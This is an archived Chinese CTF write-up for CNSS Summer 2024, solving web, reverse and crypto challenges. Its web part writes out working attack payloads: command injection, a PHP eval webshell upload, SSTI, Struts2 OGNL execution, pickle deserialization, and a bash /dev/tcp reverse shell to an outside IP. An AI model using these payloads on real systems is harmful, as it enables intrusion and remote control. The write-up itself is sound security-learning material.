---
title: CNSS Summer 2024 WriteUp
author: HvAng
blog_name: HvAng's Nests
blog_url: https://hvang10.github.io/
source_url: https://hvang10.github.io/2024/09/07/CNSS-Summer-2024-WriteUp
published_at: '2024-09-07'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Web-learn
summary: Web 🦴 babyHTTP 考点GET POST Cookie，HTTP基础知识 🙋🏼‍♀️ PHPinfo 考点phpinfo() http://111.229.23.244:50002/phpinfo.php ctrl+f，搜索cnss
  🥇 我得再快点 利用正则表达式获取前端数据的Key的值，进行md5加密，再P...
license: 版权归原作者所有
content_hash: sha256:b06e37ec4facff4b6197777b362dfb0c2f9ce67a67f8827d7992c662d4edf739
---

> **原文标题**：CNSS Summer 2024 WriteUp
> **作者 / 博客**：HvAng（[HvAng's Nests](https://hvang10.github.io/)）
> **原文链接**：<https://hvang10.github.io/2024/09/07/CNSS-Summer-2024-WriteUp>
> **发布日期**：2024-09-07 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Web

## 🦴 babyHTTP

考点`GET POST Cookie`，`HTTP基础知识`

![](./images/01.webp)

## 🙋🏼‍♀️ PHPinfo

考点`phpinfo()`

`http://111.229.23.244:50002/phpinfo.php`
`ctrl+f`，搜索`cnss`

## 🥇 我得再快点

利用正则表达式获取前端数据的`Key`的值，进行`md5`加密，再`Python`访问`payload`

```py
import requests
import re
from hashlib import md5
url = 'http://152.136.11.155:10103'
# 循环获取页面内容
while True:
    response = requests.get(url, timeout=1)
    # 使用正则表达式匹配Key后面的字符串
    pattern = r'Key : (\w+)'
    # 搜索匹配的字符串
    match = re.search(pattern, response.text)
    s = match.group(1)
    str = md5(s.encode()).hexdigest()
    url = f'http://152.136.11.155:10103/check?value={str}'
    print(url)
    res = requests.get(url)
    print(res.text)
    break
```

考点`编写数据提取的脚本能力？`

## 🏓 Ping

```php
if (isset($_POST['ip'])){
    $ip = $_POST['ip'];
    $ping_result = ping($ip);
    echo nl2br($ping_result);
    }
```

应该是过滤了某些命令拼接符`;|`等，换行符`%0a`绕过，然后是空格绕过`%09`
`post: ip=127.0.0.1%0acat%09/f*`

考点`127.0.0.1 %0a ls %09 cat *`

## 🐶 CNSS娘の宠物商店

先试试万能密码
`admin ， 1'or'1'='1`

考点`简单的SQL注入`

## 🎮 2048

无法使用`bp`抓包(目的也是为了修改分数)

查看`js`文件，发现`F12`被禁用，点击`Flag`按钮再`F12`

发现没有`flag`相关信息(特殊编码之类的)，我觉得可以修改`js`文件里的`score`的加分规则，火狐修改不了，但谷歌浏览器应该可以(暂未试验)，或者把网页下载下来再修改

使用到了控制台

![](./images/02.webp)

此时分数已经被修改成功

考点`简单的js小游戏`

## 👤 换个头像先

经典老题，前端检验文件后缀
`1.png`，内容为`<?php eval($_GET['1']);?>`

`bp`抓包，改为`1.php`

然后在网络中找到上传路径访问
`http://152.136.11.155:10107/avatars/a799bfa76e49bb0e43190454ff941710/1.php?1=system("cat /flag");`

`cnss{D4ng3r0us_Fl13_UpI0ad!}`
考点`抓包绕过前端检验`

PS: 如上次`NewStarCTF2023`一样，命令没有反应，怎么办呢？换一个浏览器。。。纯坑爹

## 🚓 can can need shell

```php
<?php
set_time_limit(0);
// 检查是否有文件上传
if (isset($_FILES['uploaded_file'])) {
    $uploadedFile = $_FILES['uploaded_file'];
    // 获取上传文件的名称
    $filename = $_FILES['uploaded_file']['name'];
    // 获取文件扩展名
    $ext = pathinfo($filename, PATHINFO_EXTENSION);
    // 检查文件大小
    $maxSize = 102400; // 以字节为单位的最大文件大小
    if ($_FILES['uploaded_file']['size'] > $maxSize) {
        die('文件大小超出限制！');
    }
    // 允许的文件扩展名
    $allowedExtensions = [ 'txt', 'jpg', 'png', 'jpeg', 'gif', 'php'];
    // 检查文件扩展名是否被允许
    if (!in_array(strtolower($ext), $allowedExtensions)) {
        die('不允许的文件类型！');
    }
    // 防火防盗防黑客
    $checkExtensions = ['php','php3','php4','php5'];
    if (in_array(strtolower($ext), $checkExtensions)) {
        $dangerous = array('eval',"[","]","`","*","+","|","url","flag","{","}","@","(",")");
        $handle = fopen($uploadedFile['tmp_name'], 'r');
        while (($line = fgets($handle)) !== false) {
            foreach($dangerous as $value){
                $res = stristr($line,$value);
                if($res != false){
                    fclose($handle);
                    die('防黑客');
                }
            }
        }
        fclose($handle);
    }
    // 检查文件上传过程中是否有错误
    if ($_FILES['uploaded_file']['error'] !== UPLOAD_ERR_OK) {
        die('文件上传出错！');
    }
    // 移动文件到指定目录
    $uploadDir = 'uploads/' . md5("CNSS".$_SERVER["REMOTE_ADDR"]) . "/";
    // 检查目录是否存在
    if (!is_dir($uploadDir)) {
        // 目录不存在，创建目录
        if (mkdir($uploadDir, 0755, true)) {
            echo "目录创建成功";
        }else{
            die('出错啦！');
        }
    }
    $randomNumber = mt_rand(1, 10000);
    //随机一个文件名
    $uploadPath = $uploadDir  . md5("CNSS". $randomNumber . basename($filename)) . "." . $ext ;
    if (move_uploaded_file($_FILES['uploaded_file']['tmp_name'], $uploadPath)) {
        echo '文件上传成功，路径如下： '. $uploadPath;
    } else {
        echo '文件上传失败！';
    }
} else {
    highlight_file(__FILE__);
}
?>
```

```bash
谁TM一开始跟我说的条件竞争。。。。
他允许后缀[ 'txt', 'jpg', 'png', 'jpeg', 'gif', 'php']
同时对['php','php3','php4','php5']这些后缀名的文件进行检测，黑名单是'eval',"[","]","`","*","+","|","url","flag","{","}","@","(",")"
这也不是条件竞争，我当时也没细看，就信了，然后我bp好像弄不了条件竞争，就下班不看了
后面被某人cue了一下，之后平台关了，在自己vps上面搭建了一下环境
思路如下，先上传一个png文件，这里没有任何检测，里面是命令执行<?php system("cat /flag");?>
然后上传php文件，include和引号没有被过滤，用于包含我们的png文件
<?php include "/var/www/html/uploads/54f29efe821e25c44ac9858175a8af1f/7a91379285d4e81fb90af4c944ca289f.png";?>
然后，访问返回的php文件路径即可
文件上传脚本
```

```html
<!DOCTYPE html>

<html lang="en">

<head>

    <meta charset="UTF-8">

    <meta name="viewport" content="width=device-width, initial-scale=1.0">

    <title>POST数据包POC</title>

</head>

<body>

<!-- action的链接，是当前题目的上传文件的链接-->

<form action="vps" method="post" enctype="multipart/form-data">

    <label for="file">文件名：</label>

    <input type="file" name="uploaded_file" id="file"><br>

    <input type="submit" name="submit" value="上传">

</form>

</body>

</html>
```

考点，`代码审计+文件包含`

## 7️⃣ EZRCCCCE

简单的7字符拼接，<https://blog.csdn.net/nzjdsds/article/details/102873187>
`payload.txt`

```bash
>hp
>1.p\\
>d\>\\
>\ -\\
>e64\\
>bas\\
>7\|\\
>XSk\\
>Fsx\\
>dFV\\
>kX0\\
>bCg\\
>XZh\\
>AgZ\\
>waH\\
>PD9\\
>o\ \\
>ech\\
ls -t>0
sh 0
```

```py
import requests

url = "http://152.136.11.155:10109/?6={0}"
print("[+]start attack!!!")
with open("C:\\Users\\27920\\Desktop\\cnss\\web\payload.txt", "r") as f:
    for i in f:
        print("[*]" + url.format(i.strip()))
        requests.get(url.format(i.strip()))

# 检查是否攻击成功
test = requests.get("http://152.136.11.155:10109/1.php")
if test.status_code == requests.codes.ok:
    print("[*]Attack success!!!")
```

最终`payload`，`http://152.136.11.155:10109/1.php?1=system("cat /flag");`

`cnss{y0u_Rea11y_kn0w_h0w_7o_k22p_fit}`
考点`拼接字符串写入一句话`
其实有反弹`shell`版，但`bash`被ban，`nc`的搞了一下没啥反应

## 🔧 where is my unserialize?

没有直接提供源码，没有`unserialize函数`，`phar`反序列化，太明显了题目
还可以查看文件，`url/file.php?file=upload_file.php`，得到信息`function.php`

```php
<?php
//show_source(__FILE__);
include "base.php";
//header("Content-type: text/html;charset=utf-8");
error_reporting(0);
function upload_file_do() {
    global $_FILES;
    $filename = md5($_FILES["file"]["name"]).".jpg";
    if(file_exists("upload/" . $filename)) {
        unlink($filename);
    }
    move_uploaded_file($_FILES["file"]["tmp_name"],"upload/" . $filename);
    echo '<script type="text/javascript">alert("上传成功喵!");</script>';
}
function upload_file() {
    global $_FILES;
    if(upload_file_check()) {
        upload_file_do();
    }
}
function upload_file_check() {
    global $_FILES;
    $allowed_types = array("gif","jpeg","jpg","png");
    $temp = explode(".",$_FILES["file"]["name"]);
    $extension = end($temp);
    if(empty($extension)) {
        echo "<h4>请选择上传的文件喵:" . "<h4/>";
    }
    else{
        if(in_array($extension,$allowed_types)) {
            return true;
        }
        else {
            echo '<script type="text/javascript">alert("Invalid file!");</script>';
            return false;
        }
    }
}
?>
```

`base.php`

```php
<?php
session_start();
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <title>CNSS</title>
    <link rel="stylesheet" href="https://cdn.staticfile.org/twitter-bootstrap/3.3.7/css/bootstrap.min.css">
    <script src="https://cdn.staticfile.org/jquery/2.1.1/jquery.min.js"></script>
    <script src="https://cdn.staticfile.org/twitter-bootstrap/3.3.7/js/bootstrap.min.js"></script>
</head>
<body>
<nav class="navbar navbar-default" role="navigation">
    <div class="container-fluid">
        <div class="navbar-header">
            <a class="navbar-brand" href="index.php">首页</a>
        </div>
        <ul class="nav navbar-nav navbra-toggle">
            <li class="active"><a href="file.php?file=">查看文件</a></li>
            <li><a href="upload_file.php">上传文件</a></li>
        </ul>
        <ul class="nav navbar-nav navbar-right">
            <li><a href="index.php"><span class="glyphicon glyphicon-user"></span><?php echo ('hello,'.$_SERVER['REMOTE_ADDR']);?></a></li>
        </ul>
    </div>
</nav>
</body>
</html>
<!--flag is in f1ag.php-->
```

`index.php`

```php
 <?php
header("content-type:text/html;charset=utf-8");
include 'base.php';
?>
```

不对啊，东西也不够啊，想起了`file.php`，得到最关键的信息`class.php`

```php
class.php
<?php
class CNSS
{
    public $shino;
    public $shin0;
    public $name;
    public function __construct($name)
    {
        $this->name=$name;
    }

    public function __wakeup()
    {
        $this->shin0 = 'cnss';
        $this->_sayhello();
    }
    public function _sayhello()
    {
        echo ('<h1>I know you are in a hurry, but don not rush yet.<h1>');
    }

    public function __destruct()
    {
        $this->shin0 = $this->name;
        echo $this->shin0.'<br>';
    }
}

class CN55
{
    public $source;
    public $params;
    public function __construct()
    {
    $this->params = array();
    }
    public function __invoke()
    {
        return $this->_get('key');
    }
    public function _get($key)
    {
        if(isset($this->params[$key])) {
            $value = $this->params[$key];
        } else {
            $value = "index.php";
        }
        return $this->file_get($value);
    }
    public function file_get($value)
    {
        $text = base64_encode(file_get_contents($value));
        return $text;
    }
}

class Show
{
    public $key;
    public $haha;
    public function __construct($file)
    {
        $this->key = $file;
        echo $this->key.'<br>';
    }
    public function __toString()
    {
        $func = $this->haha['hehe'];
        return $func();
    }
    public function __call($key,$value)
    {
        $this->$key = $value;
    }
    public function _show()
    {
        if(preg_match('/http|https|file:|gopher|dict|\.\.|f1ag/i',$this->source)) {
            die('<h1>hackerrrrrr!<br>join CNSS~<h1>');
        } else {
            highlight_file($this->source);
        }
    }
    public function __wakeup()
    {
        if(preg_match("/http|https|file:|gopher|dict|\.\./i", $this->source)) {   //Do you know 'Php ARchive'?
            echo "hacker~";
            $this->source = "index.php";
        }
    }
}
?>
```

![](./images/03.webp)

首先注意到`file_get_contents`这个函数，让它作为出口，但是没有输出，使用到`CNSS`的析构函数(echo)，同时`Show`的`__toString()`方法触发`CN55`的`__invoke()`方法

本题不会触发`__wakeup()`，就不用进行绕过了

```php
<?php
class CNSS
{
    public $shino;
    public $shin0;
    public $name;
}
class CN55
{
    public $source;
    public $params;
}
class Show
{
    public $key;
    public $haha;
}
$a = new CNSS();
$a->name = new Show();
$a->name->haha['hehe'] = new CN55();
$a->name->haha['hehe']->params['key'] = "f1ag.php";
@unlink("phar.phar");
$phar = new Phar("phar.phar"); //后缀名必须为phar
$phar->startBuffering();
$phar->setStub("GIF89a" . "<?php __HALT_COMPILER(); ?>"); //设置stub
$phar->setMetadata($a); //将自定义的meta-data存入manifest
$phar->addFromString("test.txt", "test"); //添加要压缩的文件
//签名自动计算
$phar->stopBuffering();
```

修改为`phar.jpg`，这个题目坏在不给我们提供文件路径得自己计算`md5(phar.jpg)`，一开始我还以为没上传成功，就不管这题了
后面学弟说要自己算，开始还拿错网站了。。。
`url/file.php?file=phar://upload/628941e623f5a967093007bf39be805f.jpg`

`CNSS{Y0u_Kn0w_PHP_v2ry_we1l!}`
考点`pop链构造+phar反序列化`

## 💻 CNSS娘の聊天室

`{{7*7}}，判断是SSTI`(默认jinja了，这个太常见了)
只把`字母`ban了，利用八进制绕过

```py
{{''.__class__.__bases__.__subclasses__()[133].__init__.__globals__.popen('cat /f*').read()}}

.__class__ => ["\137\137\143\154\141\163\163\137\137"]
.__base__ => ["\137\137\142\141\163\145\137\137"]
.__subclasses__ => ["\137\137\163\165\142\143\154\141\163\163\145\163\137\137"]
.__init__ => ["\137\137\151\156\151\164\137\137"]
.__globals__ => ["\137\137\147\154\157\142\141\154\163\137\137"]
.popen => ["\160\157\160\145\156"]
cat /f* => "\143\141\164\40\57\146\52"
.read => ["\162\145\141\144"]

{{''['\137\137\143\154\141\163\163\137\137']["\137\137\142\141\163\145\137\137"]["\137\137\163\165\142\143\154\141\163\163\145\163\137\137"]()[133]["\137\137\151\156\151\164\137\137"]["\137\137\147\154\157\142\141\154\163\137\137"]["\160\157\160\145\156"]("\143\141\164\40\57\146\52")["\162\145\141\144"]()}}
```

```py
import requests

for i in range(500):
    url="http://127.0.0.1:5000/?name={{().__class__.__bases__[0].__subclasses__()["+str(i)+"]}}"
    res = requests.get(url=url)
    if 'os._wrap_close' in res.text:
        print(i)
```

`CNSS{y0u_Fxxking_ru1n3d_My_ch4tr00m!}`

考点`无字母八进制绕过SSTI`

## 🏪 CNSS娘のFlag商店

`main.py`

```py
# encoding: utf-8
import os
import pickle

import buyInfo
import flask

app = flask.Flask(__name__)
flag = os.environ.get('FLAG')

class Hi():
    def __init__(self, name, money):
        self.name = name
        self.money = money

    def __eq__(self, other):
        return self.name == other.name and self.money == other.money

@app.route('/')
def index():
    user = flask.request.args.get('user')
    if user is None:
        return 'View code in /code to buy flag.'
    if 'R' in user.upper():
        return '臭要饭的别挡我财路'

    user = pickle.loads(user.encode('utf-8'))
    print(user.name, user.money)
    print(buyInfo.NAME,  buyInfo.MONEY)
    if user == Hi(buyInfo.NAME,  buyInfo.MONEY):
        buyInfo.reset()
        return f'CNSS娘最喜欢富哥啦，这是你要的flag {flag}'

    return '臭要饭的别挡我财路'

@app.route('/code')
def code():
    file = 'code.zip'
    return flask.send_file(file, mimetype='application/zip')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8888)
```

`buyInfo.py`

```py
NAME = "Rich"
MONEY = 2000

def reset():
    global NAME, MONEY
    NAME = "Rich"
    MONEY = 2000
```

重点是不能出现`r R`，但又要是`Rich`，关注到`user = pickle.loads(user.encode('utf-8'))`，很明显的`pickle`反序列化，ban了`R指令`，`__reduce__`就无法使用了，类似于`PHP`中的`__wakeup`(触发反序列化就自动调用)
接下来，手搓`opcode`
<https://www.cnblogs.com/cioi/p/12464592.html>
<https://goodapple.top/archives/1069>
[https://www.kinsomnia.cn/index.php/2023/12/11/pickle反序列化/](https://www.kinsomnia.cn/index.php/2023/12/11/pickle%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
<https://tttang.com/archive/1782/>
<https://xz.aliyun.com/t/7436>
[http://ngc660.cn/2022/11/最近碰到的-python-pickle-反序列化小总结/](http://ngc660.cn/2022/11/%E6%9C%80%E8%BF%91%E7%A2%B0%E5%88%B0%E7%9A%84-python-pickle-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%B0%8F%E6%80%BB%E7%BB%93/)
本地试验一下，同时也熟悉一下`c o i`三种操作码

```py
十六进制编码绕过
(S'\x52ich'
I2000
i__main__
Hi
.
payload: (S'\x52ich'%0aI2000%0ai__main__%0aHi%0a.

unicode编码绕过
(V\u0052ich
I2000
i__main__
Hi
.
payload: (V\u0052ich%0aI2000%0ai__main__%0aHi%0a.

或者c操作码从buyInfo全局变量引入进来，有点小复杂的感jio
(i__main__
Hi
(dS'money'
I2000
sS'name'
cbuyInfo
NAME
sb.
payload: (i__main__%0aHi%0a(dS'money'%0aI2000%0asS'name'%0acbuyInfo%0aNAME%0asb.
```

`CNSS{fl4g_0nly_f0r_r1ch_k1d5}`
考点`pickle反序列化R指令绕过`

## 😽 Tomcat?cat~

```bash
python .\Struts2Scan.py -u http://152.136.11.155:10110/user.action

 ____  _              _       ____    ____
/ ___|| |_ _ __ _   _| |_ ___|___ \  / ___|  ___ __ _ _ __
\___ \| __| '__| | | | __/ __| __) | \___ \ / __/ _` | '_ \
 ___) | |_| |  | |_| | |_\__ \/ __/   ___) | (_| (_| | | | |
|____/ \__|_|   \__,_|\__|___/_____| |____/ \___\__,_|_| |_|

                                      Author By HatBoy

[+] 正在扫描URL:http://152.136.11.155:10110/user.action
[*] ----------------results------------------
[*] http://152.136.11.155:10110/user.action 存在漏洞: S2-016
```

`payload`参考<https://blog.csdn.net/qq_36241198/article/details/114937777>

```bash
任意命令执行 env 打印环境变量，存在fake flag
redirect:%24%7B%23context%5B%27xwork.MethodAccessor.denyMethodExecution%27%5D%3Dfalse%2C%23f%3D%23_memberAccess.getClass%28%29.getDeclaredField%28%27allowStaticMethodAccess%27%29%2C%23f.setAccessible%28true%29%2C%23f.set%28%23_memberAccess%2Ctrue%29%2C@org.apache.commons.io.IOUtils@toString%28@java.lang.Runtime@getRuntime%28%29.exec%28%27env%27%29.getInputStream%28%29%29%7D

ls / 没有找到flag，不是一般的网站的根目录
redirect%3A%24%7B%23a%3D(new%20java.lang.ProcessBuilder(new%20java.lang.String%5B%5D%20%7B%22ls%22%2C%22/usr/local/tomcat/webapps/ROOT%22%7D)).start()%2C%23b%3D%23a.getInputStream()%2C%23c%3Dnew%20java.io.InputStreamReader%20(%23b)%2C%23d%3Dnew%20java.io.BufferedReader(%23c)%2C%23e%3Dnew%20char%5B50000%5D%2C%23d.read(%23e)%2C%23matt%3D%20%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse')%2C%23matt.getWriter().println%20(%23e)%2C%23matt.getWriter().flush()%2C%23matt.getWriter().close()%7D

爆网站根目录 /usr/local/tomcat/webapps/ROOT/
redirect%3A%24%7B%23req%3D%23context.get%28%27com.opensymphony.xwork2.dispatcher.HttpServletRequest%27%29%2C%23a%3D%23req.getSession%28%29%2C%23b%3D%23a.getServletContext%28%29%2C%23c%3D%23b.getRealPath%28%22%2F%22%29%2C%23matt%3D%23context.get%28%27com.opensymphony.xwork2.dispatcher.HttpServletResponse%27%29%2C%23matt.getWriter%28%29.println%28%23c%29%2C%23matt.getWriter%28%29.flush%28%29%2C%23matt.getWriter%28%29.close%28%29%7D

从根目录往上翻，cat不动flaaaaaaag，笑嘻了，是个文件夹，/usr/local/tomcat/webapps/flaaaaaaag/flag.jsp
redirect%3A%24%7B%23a%3D(new%20java.lang.ProcessBuilder(new%20java.lang.String%5B%5D%20%7B%22cat%22%2C%22/usr/local/tomcat/webapps/flaaaaaaag/flag.jsp%22%7D)).start()%2C%23b%3D%23a.getInputStream()%2C%23c%3Dnew%20java.io.InputStreamReader%20(%23b)%2C%23d%3Dnew%20java.io.BufferedReader(%23c)%2C%23e%3Dnew%20char%5B50000%5D%2C%23d.read(%23e)%2C%23matt%3D%20%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse')%2C%23matt.getWriter().println%20(%23e)%2C%23matt.getWriter().flush()%2C%23matt.getWriter().close()%7D
```

`CNSS{t0mcat_!s_4_cute_cat_m1a0!}`
话说它的`fake flag: FLAG=flag{7r0m_jwt_t0_struts2}`，也让我一度怀疑，这里有`jwt`吗？乱蛊惑人

考点`struts2漏洞`

## 💽 newsql()

`MySQL8`新特性注入，有点事，然后`SQL注入`又不是很想看，后续无……

## 🔪 CNSS娘の自助Flag商店

这次不返回`flag`了，没有回显，`flag is in /flag.txt`，考虑反弹`shell`(可以不装富哥了这次，拿了flag就走)
注意编码`&`

```py
(cos
system
S'bash -c "bash -i >& /dev/tcp/ip/port 0>&1"'
o.

payload: (cos%0asystem%0aS%27bash%20-i%20>%26%20/dev/tcp/8.138.168.65/443%200>%261%27%0ao.

(S'bash -i >& /dev/tcp/8.138.168.65/443 0>&1'
ios
system
.

payload: (S%27bash%20-i%20>%26%20/dev/tcp/8.138.168.65/443%200>%261%27%0aios%0asystem%0a.
```

`CNSS{fl4g_f0r_smArt_k1ds}`
考点`pickle反序列化反弹shell`

## 🐣 没有人比我更懂RuoYi()

<https://forum.butian.net/share/2796>
小看了一下，然后有事，后续无……

# Pwn

## 😯nc? nc!

显而易见的`pwn`签到，`ls`，`cat flag`

# Reverse

## 😍 那个女人

![](./images/04.webp)

考点`IDA的使用`

## 😭我的flag碎了一地

```c
puts("Hint:");
puts("1. Open in IDA and Learn about `Strings` to find the first part of the flag");
puts("2. Learn about `Functions` to find the second part of the flag which is the name of a function");
puts("3. The hint for the last part is in the function you found in the second part");
```

`flag1`，`shift+F12`，查找字符串

`flag2`，`Functions`

![](./images/05.webp)

`flag3`

```c
puts("Learn about `Xref` and Find out which function refers me to get the last part of the flag!");
```

`views–>Open subsviews–>Function Call`

![](./images/06.webp)

`CNSS{My_fl@g_h4s_br0ken_4parT_Bu7_Y0u_c@n_f1x_1t!}`
考点(每年必出老题)`IDA的基本使用`

## ♾️ 亦真亦或亦假

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  __int64 v4[12]; // [rsp+20h] [rbp-60h] BYREF
  int v5; // [rsp+80h] [rbp+0h]
  __int64 v6[12]; // [rsp+90h] [rbp+10h] BYREF
  int v7; // [rsp+F0h] [rbp+70h]
  int i; // [rsp+FCh] [rbp+7Ch]

  _main(argc, argv, envp);
  v6[0] = 0x731047656E6F7579i64;
  v6[1] = 0x761B45794B10407Di64;
  v6[2] = 0x6E005B71491F585Fi64;
  v6[3] = 0x45045205575D01i64;
  memset(&v6[4], 0, 64);
  v7 = 0;
  memset(v4, 0, sizeof(v4));
  v5 = 0;
  printf("Input your flag: ");
  scanf("%s", v4);
  eNc0d3(v4);
  for ( i = 0; i <= 30; ++i )
  {
    if ( *((_BYTE *)v4 + i) != *((_BYTE *)v6 + i) )
    {
      printf("Wrong!\n");
      return 0;
    }
  }
  printf("Correct!\n");
  return 0;
}

__int64 __fastcall eNc0d3(__int64 a1)
{
  __int64 result; // rax
  int i; // [rsp+8h] [rbp-8h]
  int v3; // [rsp+Ch] [rbp-4h]

  v3 = 26;
  for ( i = 0; ; ++i )
  {
    result = *(unsigned __int8 *)(a1 + i);
    if ( !(_BYTE)result )
      break;
    *(_BYTE *)(i + a1) = v3++ ^ *(_BYTE *)(a1 + i);
  }
  return result;
}
```

```py
c = [0x79, 0x75, 0x6F, 0x6E, 0x65, 0x47, 0x10, 0x73,
     0x7D, 0x40, 0x10, 0x4B, 0x79, 0x45, 0x1B, 0x76,
     0x5F, 0x58, 0x1F, 0x49, 0x71, 0x5B, 0x00, 0x6E,
     0x01, 0x5D, 0x57, 0x05, 0x52, 0x04, 0x45, 0x00]
key = 26
for i in range(32):
    print(chr(c[i] ^ (key+i)), end='')
```

`cnss{X0R_c4n_b3_us3d_t0_3nc0d3}`
注意是小端序

考点`简单异或`

## 🍵 茶杯头大冒险

```c
__int64 __fastcall encrypt(unsigned int *a1, unsigned int *a2)
{
  __int64 result; // rax
  unsigned int i; // [rsp+10h] [rbp-10h]
  unsigned int v4; // [rsp+14h] [rbp-Ch]
  unsigned int v5; // [rsp+18h] [rbp-8h]
  unsigned int v6; // [rsp+1Ch] [rbp-4h]

  v6 = *a1;
  v5 = a1[1];
  v4 = 0;
  for ( i = 0; i <= 0x1F; ++i )
  {
    v6 += (((v5 >> 5) ^ (16 * v5)) + v5) ^ (a2[v4 & 3] + v4);
    v4 += 289739793;
    v5 += (((v6 >> 5) ^ (16 * v6)) + v6) ^ (a2[(v4 >> 11) & 3] + v4);
  }
  *a1 = v6;
  result = v5;
  a1[1] = v5;
  return result;
}
```

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  _DWORD Str[8]; // [rsp+20h] [rbp-60h] BYREF
  int v5[8]; // [rsp+40h] [rbp-40h]
  unsigned int v6[6]; // [rsp+60h] [rbp-20h] BYREF
  int j; // [rsp+78h] [rbp-8h]
  int i; // [rsp+7Ch] [rbp-4h]

  _main();
  v6[0] = 429459223;
  v6[1] = 537200643;
  v6[2] = 537462290;
  v6[3] = 537006083;
  v5[0] = -999025570;
  v5[1] = 970203505;
  v5[2] = -181949973;
  v5[3] = -483739382;
  v5[4] = 1062983671;
  v5[5] = -697079924;
  printf("input the flag: \n");
  scanf("%s", Str);
  if ( strlen((const char *)Str) == 24 )
  {
    for ( i = 0; i <= 4; ++i )
      encrypt(&Str[i], v6);
    for ( j = 0; j <= 5; ++j )
    {
      if ( Str[j] != v5[j] )
      {
        printf("it's not my teapot!");
        return 0;
      }
    }
    printf("Oh my god, you made it?!");
    system("pause");
    return 0;
  }
  else
  {
    printf("the length is NSFW~~~");
    return 0;
  }
}
```

`XTEA`<https://bbs.kanxue.com/thread-266933.htm>
24位的`flag`

```c
#include <cstdio>
#include <cstdint>

void decrypt(int32_t* v, uint32_t* key)
{
	uint32_t v0 = v[0], v1 = v[1];
	uint32_t delta = 289739793;
	uint32_t sum = delta << 5;

	for (int i = 0; i < 32; i++)
	{
		v1 -= (((v0 << 4) ^ (v0 >> 5)) + v0) ^ (sum + key[(sum >> 11) & 3]);
		sum -= delta;
		v0 -= (((v1 << 4) ^ (v1 >> 5)) + v1) ^ (sum + key[sum & 3]);
	}

	v[0] = v0;
	v[1] = v1;
	return;
}

int main()
{
	uint32_t key[4];
	key[0] = 429459223;
	key[1] = 537200643;
	key[2] = 537462290;
	key[3] = 537006083;

	int32_t enc[12];
	enc[0] = -999025570;
	enc[1] = 970203505;
	enc[2] = -181949973;
	enc[3] = -483739382;
	enc[4] = 1062983671;
	enc[5] = -697079924;

	for (int i = 4; i >= 0; i--)
		decrypt(&enc[i], key);

	for (int i = 0; i <= 5; i++)
	{
		printf("%c", enc[i] & 0xFF);
		printf("%c", (enc[i] & 0xFF00) >> 8);
		printf("%c", (enc[i] & 0xFF0000) >> 16);
		printf("%c", (enc[i] & 0xFF000000) >> 24);
	}
	putchar('\\n');
	return 0;
}
```

`cnss{Enj0y_te4_W!th_me!}`
考点`XTEA加密算法`

## ✈️ 打飞机高手

如果`ida`有装`keypatch`这个插件的话就能直接通过更改汇编语句从而`patch`机器码
<https://github.com/keystone-engine/keypatch>
下载`Keypatch.py`复制到插件目录`IDA 7.0\plugins\Keypatch.py`
下载安装`keystone python`模块，64位系统只需要安装这一个就行
<https://github.com/keystone-engine/keystone/releases/download/0.9.1/keystone-0.9.1-python-win64.msi>
(IDA打开一个文件之后，Edit没看见Patch，即没成功)如果不行(可能需要)继续安装

```bash
pip install keystone-engine # 安装
pip install keystone-engine --upgrade # 已有，则升级
```

![](./images/07.webp)

修改汇编语句的分数为`01h`，这个0是必须的十六进制是这样的，一路点击`patch`，最后那个不知道什么取消掉就好(不造啊)
然后，`Patch program`>`apply patches to input file`
重新打一次飞机即可(bushi，空格是射击)
好像会`patch`了()

`cnss{w0w_y0u_4r3_7he_m4st3r_0f_h1tt1ng_p1an3s!}`
考点`patch 汇编语句修改`

# Crypto

## 🔮 cnss娘的谜语

```py
"""
import base64
# secret is a local file, flag is unknown to you. Try to find it.
from secret import flag
assert type(flag) == str
flag = flag.encode()
length = len(flag)
assert length % 4 == 0
L = length // 4
secret1 = bytes_to_long(flag[:L])
secret2 = flag[L:2*L].hex()
secret3 = bin(int(flag[2*L:3*L].hex(), 16))
secret4 = base64.b64encode(flag[3*L:])

secret1 = 30772543014919602267414633191
secret2 = 'bc96e7a081e698afe5ada620'
secret3 = '0b10000110111001001111001011100000111010001101111001000001110011110011010100001001110011110101100'
secret4 = b'rOS4gOatpeOAgiF9'
"""
from Crypto.Util.number import *
import base64
secret1 = 30772543014919602267414633191
secret2 = 'bc96e7a081e698afe5ada620'
secret3 = '0b10000110111001001111001011100000111010001101111001000001110011110011010100001001110011110101100'
secret4 = b'rOS4gOatpeOAgiF9'
flag1 = long_to_bytes(secret1)
flag2 = long_to_bytes(int(secret2, 16))
flag3 = long_to_bytes(int(secret3[2:], 2))
flag4 = base64.b64decode(secret4)
print((flag1+flag2+flag3+flag4).decode())
```

`cnss{学会编码是学 Crypto 的第一步。!}`
考点`基本的字符串`

## 🐬 水龙吟

```py
"""
from Crypto.Util.number import *
from secret import flag
m = bytes_to_long(flag)
p = 4873905926740615531018463661385452170898784133203367799135441645830937750628221985822405430005703937197770247575076559744236744538228018031486049820173674
g = 2593552830271406523114019117101950399687742243315195843514987700785182656087120211241524521448500935829478648514527037446437576680778419567396094750508622
c = 0
for i in range(m):
    c = (c + g) % p
print(f'{c = }')
c = 3431276814099066030808269572939347769420622699894452016972504433264414095698239241816562301198442206498226641308404105790355301176892588988847042699636406
"""
from Crypto.Util.number import *
def exgcd(a, b):
    if b == 0:
        return 1, 0, a
    x, y, q = exgcd(b, a % b)
    x, y = y, (x - a // b * y)
    return x, y, q
def LiEu(a, b, m):
    # ax = b % m
    x, y, q = exgcd(a, m)
    if b % q == 0:
        m = m//q
        return ((x*b//q + m) % m)
p =
g =
c =
flag = LiEu(g, c, p)
print(long_to_bytes(flag))
```

ax≡b (mod m)ax\equiv b\ (mod\ m)ax≡b (mod m)
等价，ax+my=b等价，ax+my=b等价，ax+my=b
ax′+my′=gcd(a,m)=dax'+my'=gcd(a,m)=dax′+my′=gcd(a,m)=d
